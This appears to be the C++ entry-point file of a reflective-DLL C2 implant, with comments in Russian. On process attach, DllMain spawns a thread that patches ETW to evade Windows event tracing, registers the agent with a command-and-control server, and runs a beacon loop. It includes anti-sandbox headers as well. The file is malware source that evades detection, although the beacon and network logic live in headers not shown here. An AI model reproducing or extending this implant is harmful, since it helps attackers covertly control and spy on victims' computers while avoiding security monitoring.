#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <windows.h>
#include "ReflectiveLoader.h"
#include "core/agent.h"
#include "core/AgentConfig.h"
#include "core/GetTargetInfo.h"
#include "Utils/etw_patching.h"
#include "anti-sandbox/antisandbox.h"

extern "C" HINSTANCE hAppInstance;

// ---------------------------------------------------------------------------
// BeaconThread — логика бикона в отдельном потоке.
// Это тот же код, что в main.cpp, но без main() — вызывается из DllMain.
// В отдельном потоке, чтобы DllMain не блокировал загрузчик (loader lock).
// ---------------------------------------------------------------------------
static DWORD WINAPI BeaconThread(LPVOID lpParameter) {
    (void)lpParameter;

    etwpatching();

    AgentConfig cfg = GetAgentConfig();
    TargetInfo  info = {};

    bool failed = false;

    for (int i = 0; i < 3; i++) {
        MyString id = RegisterAgent(info, cfg);
        if (id.empty()) {
            failed = true;
        }
        Sleep(1000);
    }

    if (failed) return 1;

    BeaconLoop(cfg);
    return 0;
}

// ---------------------------------------------------------------------------
// DllMain — точка входа reflective DLL.
// ReflectiveLoader (Stephen Fewer) после маппинга DLL в память вызывает
// DllMain(hAppInstance, DLL_PROCESS_ATTACH, NULL).
// Мы запускаем бикон в отдельном потоке и сразу возвращаемся, чтобы
// не держать loader lock.
// ---------------------------------------------------------------------------
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD dwReason, LPVOID lpReserved) {
    BOOL bReturnValue = TRUE;
    switch (dwReason) {
        case DLL_QUERY_HMODULE:
            if (lpReserved != NULL)
                *(HMODULE *)lpReserved = hAppInstance;
            break;

        case DLL_PROCESS_ATTACH: {
            hAppInstance = hinstDLL;
            // запускаем бикон в отдельном потоке — DllMain не блокируется
            HANDLE hThread = CreateThread(NULL, 0, BeaconThread, NULL, 0, NULL);
            if (hThread)
                CloseHandle(hThread);
            break;
        }

        case DLL_PROCESS_DETACH:
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
            break;
    }
    return bReturnValue;
}
